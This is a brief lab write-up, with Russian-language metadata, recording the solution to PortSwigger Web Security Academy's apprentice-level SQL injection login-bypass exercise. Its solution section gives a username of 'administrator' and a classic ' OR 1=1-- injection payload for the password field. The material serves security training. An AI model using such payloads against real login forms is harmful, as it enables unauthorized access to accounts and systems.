# Lab: SQL injection vulnerability allowing login bypass

| | |
|---|---|
| **Платформа / Событие** | PortSwigger Web Security Academy |
| **Категория** | sqli |
| **Сложность** | APPRENTICE |
| **Статус** | done |
| **Дата решения** | 2026-11-15 |
| **Ссылка на таск** | https://portswigger.net/web-security/sql-injection/lab-login-bypass |

## Task

This lab contains a SQL injection vulnerability in the login function.

To solve the lab, perform a SQL injection attack that logs in to the application as the administrator user.

## Solution

```bash
login: administrator
password:' OR 1=1-- 
```

## Image

![result](fig.png)

